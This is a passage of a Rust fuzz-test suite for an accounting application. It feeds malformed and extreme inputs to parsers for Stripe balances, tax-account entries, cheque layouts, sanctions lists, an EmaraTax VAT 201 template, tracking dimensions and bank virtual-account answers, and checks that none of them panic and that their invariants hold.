            {"id":"txn_1","type":"charge","amount":105000,"fee":3300,"currency":"aed","created":1794823200,
             "source":{"id":"ch_1","payment_intent":"pi_1"}},
            {"id":"txn_2","type":"payout","amount":-356300,"fee":0,"currency":"aed","created":1794996000,"source":"po_1"},
            {"id":"txn_3","type":"refund","amount":-5000,"fee":0,"currency":"kwd","created":1794996001,"source":{"id":"re_1"}}]}"#;
        const D: &[&[u8]] = &[
            b"\"amount\":",
            b"9223372036854775807",
            b"-9223372036854775808",
            b"\"created\":",
            b"253402300800",
            b"\"source\":",
            b"null",
            b"\"type\":",
            b"\"fee\":",
            b"{}",
            b"[]",
        ];
        fuzz(
            "stripe balance",
            seeds(&[
                page,
                r#"{"available":[{"currency":"aed","amount":101}],"pending":[],"date":"2026-12-01","currency":"AED","net":"0.01"}"#,
                r#"{"data":[{"type":"adjustment","source":"dp_1","amount":-100,"fee":-1,"id":"dispute","created":1794823200}]}"#,
            ]),
            D,
            nasty_texts(),
            3000,
            |b| {
                let Ok(v) = serde_json::from_slice::<Value>(b) else { return };
                let entries = v["data"].as_array().map_or(0, Vec::len);
                let _ = crate::payments::stripe_total(&v, "AED");
                let _ = crate::payments::payout(&v, "AED", Decimal::ONE, "2026-12-01");
                let lines = crate::payments::balance_lines(&v);
                assert!(lines.len() <= 2 * entries);
                for l in &lines {
                    assert!(l.line.reference.as_ref().is_none_or(|r| r.chars().count() <= 200));
                    assert!(l.line.description.chars().count() <= 60 && l.currency.chars().count() <= 3);
                }
            },
        );
        let lines = crate::payments::balance_lines(&serde_json::from_str(page).unwrap());
        assert_eq!(lines.len(), 4, "a charge, its fee, a payout and a refund");
        assert_eq!((lines[0].line.amount, lines[1].line.amount), (Decimal::new(105000, 2), Decimal::new(-3300, 2)));
        assert_eq!(lines[3].line.amount, Decimal::new(-5000, 3), "thousandths in KWD");
    }

    /// The FTA account worked out from entries as a crafted backup could restore them (`tax_account::compute`):
    /// any kinds, signs, dates to the calendar's edges and dangling references never panic.
    #[test]
    fn fuzz_tax_account() {
        use crate::tax_account::{Entry, compute, late_payment};
        use time::{Date, Duration};
        let mut rng = Rng::new(0x7a8_0b94);
        let days = [Date::MIN, Date::MAX, Date::from_calendar_date(2026, time::Month::January, 31).unwrap()];
        let entries = [
            "assessed",
            "payment",
            "penalty",
            "opening",
            "offset",
            "refund_requested",
            "refund_decided",
            "refund_paid",
            "x",
        ];
        // NUMERIC(18, 2): what the column holds at most, whatever a backup says.
        let amounts = ["0", "-0.01", "0.01", "-9999999999999999.99", "9999999999999999.99", "-5000", "3000.5"];
        for _ in 0..iterations(300) {
            let ids: Vec<uuid::Uuid> = (0..4).map(|_| uuid::Uuid::from_u128(rng.next() as u128)).collect();
            let mut list = Vec::new();
            for _ in 0..rng.below(12) {
                let day = |rng: &mut Rng| {
                    let base = *rng.pick(&days);
                    base.checked_add(Duration::days(rng.below(800) as i64 - 400)).unwrap_or(base)
                };
                list.push(Entry {
                    id: *rng.pick(&ids),
                    kind: rng.pick(&["vat", "excise", "ct", ""]).to_string(),
                    period_start: (rng.below(2) == 0).then(|| day(&mut rng)),
                    disclosure_id: (rng.below(3) == 0).then(|| *rng.pick(&ids)),
                    entry: rng.pick(&entries).to_string(),
                    amount: rng.pick(&amounts).parse::<Decimal>().unwrap(),
                    on_date: day(&mut rng),
                    due_on: (rng.below(2) == 0).then(|| day(&mut rng)),
                    origin_end: (rng.below(2) == 0).then(|| day(&mut rng)),
                    arose_on: (rng.below(2) == 0).then(|| day(&mut rng)),
                    authority_decision: rng.below(2) == 0,
                    refund_id: (rng.below(2) == 0).then(|| *rng.pick(&ids)),
                    reference: Some(rng.text(20)),
                    bank_tx_id: None,
                });
            }
            let today = day_of(&mut rng, &days);
            let acc = compute(&list, today);
            assert!(acc.obligations.len() + acc.lots.len() <= 2 * list.len());
            let _ = late_payment("vat", Decimal::ONE, today, &[], Date::MAX);
        }
        fn day_of(rng: &mut Rng, days: &[Date]) -> Date {
            *rng.pick(days)
        }
    }
}

// ---------------------------------------------------------------------------
// Cheques (cheques.rs, words.rs)
// ---------------------------------------------------------------------------

mod cheques {
    use super::*;

    /// A cheque book's layout as a member sends it (`cheques::put_layout`) and amounts in words: checking and printing
    /// never panic, and what passes the check prints inside its leaf (docs/BANK.md "Printing cheques"); any amount reads
    /// "… Only" and «فقط … لا غير».
    #[test]
    fn fuzz_cheque_layouts_and_amount_words() {
        let s = seeds(&[
            r#"{"preset":"standard","width":203.2,"height":88.9,"date":{"x":150,"y":13},"date_pitch":5.5,"payee":{"x":24,"y":30},"payee_width":140,"words":{"x":24,"y":40},"words_width":120,"words_gap":8,"figures":{"x":195,"y":46},"crossing":{"x":6,"y":8},"language":"ar","font":10}"#,
            r#"{"width":120,"height":50,"date":{"x":0,"y":0},"date_pitch":12,"language":"en","font":14}"#,
            "1234567.89",
            "0.995",
            "-79228162514264337593543950335",
        ]);
        const D: &[&[u8]] = &[
            b"\"width\":",
            b"\"height\":",
            b"1e39",
            b"-0",
            b"NaN",
            b"\"language\":\"ar\"",
            b"\"date_pitch\":",
            b"999999999999999.99",
            b"{",
            b"}",
        ];
        fuzz("cheque layouts", s, D, nasty_texts(), 300, |b| {
            if let Ok(layout) = serde_json::from_slice::<crate::pdf::ChequeLayout>(b) {
                let mut e = crate::validate::Errors::default();
                layout.validate(&mut e);
                if e.0.is_empty() {
                    let leaf = crate::pdf::Leaf {
                        layout,
                        date: time::Date::from_calendar_date(2026, time::Month::December, 31).unwrap(),
                        payee: lossy(b).chars().take(200).collect(),
                        words: crate::words::amount_words(Decimal::from(1250), "AED").1,
                        figures: "**1,250.00**".into(),
                        payee_only: true,
                    };
                    assert!(crate::pdf::cheques(&[leaf]).is_ok());
                }
            }
            if let Ok(d) = lossy(b).trim().parse::<Decimal>() {
                for c in ["AED", "SAR", "KWD", "XYZ"] {
                    let (en, ar) = crate::words::amount_words(d, c);
                    assert!(en.ends_with("Only") || en.ends_with(c), "{en}");
                    assert!(ar.starts_with("فقط") || ar.ends_with(c), "{ar}");
                }
            }
        });
    }
}

#[test]
fn fuzz_sanctions_list() {
    let xml = r#"<CONSOLIDATED_LIST><INDIVIDUAL><FIRST_NAME>Muhammad</FIRST_NAME><SECOND_NAME>Al-X</SECOND_NAME><INDIVIDUAL_DATE_OF_BIRTH><DATE>1980-01-15</DATE></INDIVIDUAL_DATE_OF_BIRTH></INDIVIDUAL></CONSOLIDATED_LIST>"#;
    const D: &[&[u8]] = &[b"<", b">", b"PK"];
    fuzz("sanctions list", seeds(&[xml]), D, nasty_texts(), 800, |b| {
        let _ = crate::sanctions::parse_list(b, "list.xml");
        let _ = crate::sanctions::parse_list(b, "list.xlsx");
    });
    assert_eq!(crate::sanctions::parse_list(xml.as_bytes(), "un.xml").len(), 1);
    assert!(crate::sanctions::parse_list(b"not a list", "list.xml").is_empty());
}

// ---------------------------------------------------------------------------
// The EmaraTax offline VAT 201 template (B098): the file, and each part the filler reads inside a valid zip
// ---------------------------------------------------------------------------

mod emaratax_template {
    use super::*;
    use std::io::Write;

    const TEMPLATE: &[u8] = include_bytes!("../tests/fixtures/emaratax/vat201-template.xlsx");
    const DICT: &[&[u8]] = &[
        b"<c r=\"H15\" s=\"82\">",
        b"</c>",
        b"<v>",
        b"</v>",
        b" t=\"s\"",
        b" t=\"inlineStr\"",
        b"<f>H13</f>",
        // The totals' formulas the filler evaluates for their cached values: a chain, a negated sum, a loop.
        b"<f>H54-H56</f>",
        b"<f>-(O13+O15)</f>",
        b"<f>H58+H39</f>",
        b"<v>-0.5</v>",
        b"<si><t>1b</t></si>",
        b"<protection locked=\"0\"/>",
        b"<calcPr",
        b" fullCalcOnLoad=\"0\"",
        b"<x:Checked>1</x:Checked>",
        b"</x:TextVAlign>",
        b"<v:shape id=\"_x0000_s1045\"",
        b"objectType=\"Radio\"",
        b"fmlaLink=\"$D$63\"",
        b" checked=\"Checked\"",
        b"PK\x03\x04",
        b"PK\x01\x02",
    ];

    /// A filled workbook (a zip again) or a refusal, never a panic.
    fn check(file: &[u8]) {
        let figures = json!({ "boxes": [{ "box": "1b", "amount": "1000.00", "vat": "50.00", "adjustment": "-10.00" }],
            "refund_requested": true, "profit_margin_scheme": false });
        if let Ok(out) = crate::emaratax::fill_vat201(file, &figures) {
            assert!(crate::return_file::zip_parts(&out, usize::MAX).is_ok());
        }
    }

    /// The template with part `name` replaced by `body`.
    fn with_part(name: &str, body: &[u8]) -> Vec<u8> {
        let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (n, b) in crate::return_file::zip_parts(TEMPLATE, usize::MAX).unwrap() {
            let stored = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
            w.start_file(n.as_str(), stored).unwrap();
            w.write_all(if n == name { body } else { &b }).unwrap();
        }
        w.finish().unwrap().into_inner()
    }

    #[test]
    fn fuzz_emaratax_template() {
        fuzz("emaratax template", vec![TEMPLATE.to_vec()], DICT, nasty_texts(), 300, check);
        let parts = crate::return_file::zip_parts(TEMPLATE, usize::MAX).unwrap();
        for name in [
            "xl/worksheets/sheet1.xml",
            "xl/sharedStrings.xml",
            "xl/styles.xml",
            "xl/workbook.xml",
            "xl/drawings/vmlDrawing1.vml",
            "xl/ctrlProps/ctrlProp3.xml",
        ] {
            let seed = parts.iter().find(|p| p.0 == name).unwrap().1.clone();
            let target = move |b: &[u8]| check(&with_part(name, b));
            // Each input that reaches the filler parses and zips the whole template: fewer runs than the cheap parsers.
            fuzz(&format!("emaratax template, {name}"), vec![seed], DICT, Vec::new(), 80, target);
        }
    }
}

mod dimensions {
    //! Tracking dimension values a client or the assistant sends (B115): any JSON, checked, and shared out whole.
    use super::*;
    use crate::dimensions::{self as dims, DimValue, Dimension};
    use uuid::Uuid;

    const DICT: &[&[u8]] = &[
        b"{",
        b"}",
        b"\"",
        b":",
        b",",
        b"100",
        b"60",
        b"40",
        b"0.01",
        b"-1",
        b"1e400",
        b"79228162514264337593543950335",
        b"null",
        b"[]",
        b"00000000-0000-0000-0000-00000000000a",
        b"00000000-0000-0000-0000-00000000000b",
    ];

    /// A branch dimension (values 10 and 11) and a department (20), required on sales.
    fn all() -> Vec<Dimension> {
        let value = |n: u128| DimValue { id: Uuid::from_u128(n), name: format!("V{n}"), archived: false };
        let dimension = |n: u128, values: Vec<DimValue>| Dimension {
            id: Uuid::from_u128(n),
            name: format!("D{n}"),
            values,
            required_on: vec!["sales".into()],
            archived: false,
            updated_at: None,
        };
        vec![dimension(1, vec![value(10), value(11)]), dimension(2, vec![value(20)])]
    }

    fn target(b: &[u8]) {
        let all = all();
        if let Ok(v) = serde_json::from_slice::<Value>(b) {
            let d = dims::from_json(&v, "dims").unwrap_or_default();
            let mut e = crate::validate::Errors::default();
            dims::check(&all, &d, "dims", Some("sales"), &mut e);
            // Whatever a line names, every amount is shared out whole: its values' parts and the unassigned rest.
            for amount in
                [Decimal::new(100_001, 2), Decimal::new(-1, 2), Decimal::ZERO, Decimal::from(1_000_000_000_000i64)]
            {
                let parts = dims::split(amount, &d, &all[0].value_ids());
                assert_eq!(parts.iter().map(|x| x.1).sum::<Decimal>(), amount, "{d:?}");
            }
        }
        // A report's value is one of the dimension's, `none`, or refused.
        let value = String::from_utf8_lossy(b);
        if let Ok(Some(f)) = dims::Filter::parse(&all, Some(Uuid::from_u128(1)), Some(&value)) {
            assert!(f.value.is_none_or(|v| all[0].value_ids().contains(&v)));
        }
    }

    #[test]
    fn fuzz_dimension_values() {
        let seeds = seeds(&[
            r#"{"00000000-0000-0000-0000-00000000000a":"60","00000000-0000-0000-0000-00000000000b":"40"}"#,
            r#"{"00000000-0000-0000-0000-000000000014":100,"00000000-0000-0000-0000-00000000000a":"100"}"#,
            "none",
        ]);
        fuzz("dimension values", seeds, DICT, nasty_texts(), 3000, target);
    }
}

/// The bank bridge's answers about virtual accounts (a company may run its own bridge): never a panic, an IBAN only
/// with valid check digits, at most 5,000 statement lines.
#[test]
fn fuzz_virtual_account_answers() {
    let account = r#"{"virtual_account":{"id":"000012345678","iban":"AE300330000000012345678","currency":"AED","status":"active","reason":"INVALID_REFERENCE"},"connection":"c"}"#;
    let lines = r#"{"lines":[{"id":"v1","booking_date":"2026-12-01","amount":"315.00","currency":"AED","description":"Transfer","reference":"TT2612010000417"}]}"#;
    const D: &[&[u8]] =
        &[b"\"status\"", b"\"active\"", b"\"not_found\"", b"\"iban\"", b"\"lines\"", b"\"amount\"", b"[", b"{"];
    fuzz(
        "virtual account answers",
        seeds(&[account, lines, r#"{"lines":[],"next_cursor":"more"}"#]),
        D,
        nasty_texts(),
        1500,
        |b| {
            let Ok(v) = serde_json::from_slice::<Value>(b) else { return };
            if let Some(a) = crate::virtual_accounts::answer(&v) {
                assert!(a.iban.as_deref().is_none_or(crate::validate::is_iban));
            }
            if let Ok(rows) = crate::virtual_accounts::statement_lines(&v) {
                assert!(rows.len() <= 5000);
                assert_eq!(rows.len(), v["lines"].as_array().unwrap().len());
            }
        },
    );
    let many = json!({ "lines": (0..6000).map(|i| json!({ "id": format!("l{i}"), "booking_date": "2026-12-01",
                                                          "amount": "1", "currency": "AED" })).collect::<Vec<_>>() });
    assert!(crate::virtual_accounts::statement_lines(&many).is_err());
}
